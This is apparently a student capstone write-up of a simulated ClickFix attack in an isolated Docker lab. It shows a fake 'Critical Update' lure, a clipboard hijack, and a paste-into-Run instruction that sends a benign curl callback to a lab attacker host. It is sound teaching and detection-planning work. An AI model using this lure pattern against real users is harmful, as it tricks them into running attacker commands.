# Undefended Attack Narrative: ClickFix Simulation

## 1. Conceptual Overview: What is ClickFix?
**ClickFix** is a social engineering technique that bypasses traditional perimeter defenses—such as email filters, browser download blockers, and Mark-of-the-Web warnings—by tricking a user into manually executing malicious code on their own system.

Instead of exploiting a software vulnerability or forcing a file download, the attacker presents an urgent, believable UI prompt (such as a fake system update, browser error, or CAPTCHA). When the victim clicks the action button, client-side JavaScript silently copies a malicious command to the clipboard and instructs the user to open a command prompt or Run dialog (`Win + R`), paste the command, and press `Enter`. Because the user initiates execution directly through legitimate system utilities—and often without needing administrative privileges—the attack evades standard download protections in an undefended environment.

---

## 2. Lab Environment
The simulation runs in an isolated Docker Compose environment (`isolated_lab_net`, bridge driver) built for **CIS 3353 (`dev-capstone`)**:

* **Attack Environment (`attack-box` / `attack-container`):** A Python 3.11 Flask server (`attack-environment/app.py`) exposed on `80:5000` (`http://localhost` from the host, `attack-box:5000` internally). It serves the ClickFix lure (`templates/lure.html`) at `/` and listens for payload callbacks at `/executed`, writing timestamped events to the `shared-logs` volume (`/shared-logs/attack.log`).
* **Victim Environment (`business-box` / `business-container`):** An Alpine Linux container running as a non-root standard user (`employee`) on `isolated_lab_net`. Even without root privileges, the container has outbound network connectivity to `attack-box:5000` (verified via `nc -zv attack-box 5000`).
* **Defense Environment (`defense-box` / `defense-container`):** Runs `wazuh/wazuh-manager:4.9.0` (port `1514:1514`) with `./defense-environment/wazuh-rules.xml` mounted to `/var/ossec/etc/rules/local_rules.xml`. For Milestone 2, `wazuh-rules.xml` is intentionally empty, leaving the environment undefended.

![Network Connectivity Verification](https://raw.githubusercontent.com/vibarra606/dev-capstone/main/docs/connectivity-proof.png)
*Figure 1: Verified connectivity from `business-container` to `attack-box` (`172.18.0.3:5000`) across `isolated_lab_net`.*

---

## 3. Simulated Attack Chain (Step-by-Step)

### Step 1: Lure Delivery (Fake Critical Update)
The victim navigates to the attacker-hosted web server (`http://localhost` / `attack-box:5000`). The Flask route `/` logs `LURE_VIEWED: <victim_ip>` to `/shared-logs/attack.log` and renders `lure.html`. The page displays a 3-second *"Checking for updates..."* loading spinner before transitioning to a **Critical Update Required** warning stating that the system is out of date and vulnerable to security risks.

![Critical Update Lure](https://raw.githubusercontent.com/vibarra606/dev-capstone/main/docs/Critical-Update.png)
*Figure 2: The deceptive "Critical Update Required" modal displayed to the victim at `http://localhost`.*

### Step 2: Clipboard Hijacking
When the victim clicks **Update Now**, embedded JavaScript executes `document.execCommand('copy')` to silently copy the simulated payload command to the clipboard:

```bash
curl http://attack-box:5000/executed
```

A fake **System Message** modal then appears with social engineering instructions:
> *"Copied! Press Win+R, paste the command, and hit Enter to update and fix the connection."*

![Command Copied to Clipboard](https://raw.githubusercontent.com/vibarra606/dev-capstone/main/docs/undefended-copy.png)
*Figure 3: Clipboard hijack and deceptive execution instructions shown after clicking "Update Now."*

### Step 3: User-Initiated Execution
Following the prompt, the victim pastes and runs `curl http://attack-box:5000/executed` as the standard `employee` user. Because no defensive controls or egress restrictions block outbound `curl` requests, the command reaches `attack-box:5000/executed`, which responds with `"ruh ro raggy"` to confirm execution.

![Payload Executed](https://raw.githubusercontent.com/vibarra606/dev-capstone/main/docs/undefended-executed.png)
*Figure 4: Successful execution of the copied `curl` command and server response.*

### Step 4: Attack Logging & Evidence of Compromise
Upon receiving the callback at `/executed`, `app.py` records `PAYLOAD_EXECUTED source=<victim_ip>` with an ISO timestamp in `/shared-logs/attack.log`, confirming end-to-end compromise of the undefended environment.

![Undefended Logs](https://raw.githubusercontent.com/vibarra606/dev-capstone/main/docs/undefended-logs.png)
*Figure 5: Attack server logs confirming both `LURE_VIEWED` and `PAYLOAD_EXECUTED` events.*

---

## 4. Key Takeaways
* **Least Privilege Alone Wasn't Enough:** Running `business-container` as a non-root `employee` user did not prevent the ClickFix callback, because `curl` requires no elevated permissions.
* **No Perimeter or Detection Controls:** No executable file was downloaded through the browser, and no custom Wazuh rules (`wazuh-rules.xml`) were active to alert on or block the execution.
* **Next Step (Defense Phase):** Mount `shared-logs` to `defense-container` and author custom Wazuh rules in `defense-environment/wazuh-rules.xml` to detect `LURE_VIEWED` and `PAYLOAD_EXECUTED` events.